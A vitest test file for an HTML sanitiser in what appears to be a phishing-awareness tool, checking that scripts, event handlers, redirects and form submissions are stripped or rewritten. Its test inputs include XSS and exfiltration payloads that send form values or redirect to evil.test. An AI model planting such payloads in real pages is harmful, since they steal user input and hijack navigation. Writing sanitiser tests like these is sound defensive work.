import { describe, expect, test } from 'vitest';
import { BEACON_TAG, hardenHtml } from './harden';

const opts = { submitUrl: '/t/s/tok', beaconUrl: '/t/b/tok' };

describe('hardenHtml', () => {
	test.each([
		'<script>location="https://evil.test/?p="+document.querySelector("input").value</script>',
		`<script data-rf-beacon="guess">1</script>`,
		'<svg><script>1</script></svg>',
		'<img src=x onerror="alert(1)">',
		'<meta http-equiv="refresh" content="0;url=https://evil.test">',
		'<base href="https://evil.test/">',
		'<iframe srcdoc="<script>1</script>"></iframe>',
		'<noscript><input name="pw"></noscript>'
	])('removes active content: %s', (payload) => {
		const out = hardenHtml(`<body>${payload}<p>ok</p></body>`);
		expect(out).not.toMatch(/<script|onerror|http-equiv|<base|<iframe|name=/i);
		expect(out).toContain('<p>ok</p>');
	});

	test.each([
		'<input title=">" name="pw">',
		'<input type="password"/name="pw">',
		'<INPUT NAME=pw>',
		'<select name="a"></select>',
		'<button name="b" formaction="https://evil.test" formmethod="get">x</button>'
	])('no field can be submitted: %s', (field) => {
		const out = hardenHtml(`<form action="https://evil.test" method="get">${field}</form>`, opts);
		expect(out).not.toMatch(/\bname=|formaction|formmethod|evil\.test|method="get"/i);
		expect(out).toContain('<form action="/t/s/tok" method="post">');
	});

	test('adds exactly one marked beacon', () => {
		const out = hardenHtml(
			`<!doctype html><html><body><p>x</p><script>navigator.sendBeacon('/t/b/tok')</script></body></html>`,
			opts
		);
		expect(out.split('<script').length).toBe(2);
		expect(out).toContain(`${BEACON_TAG}try{navigator.sendBeacon("/t/b/tok")}`);
	});

	test('a form on the awareness page sends nothing', () => {
		expect(hardenHtml('<form action="/x"><input name="a"></form>')).toContain(
			'<form method="dialog"><input></form>'
		);
	});
});
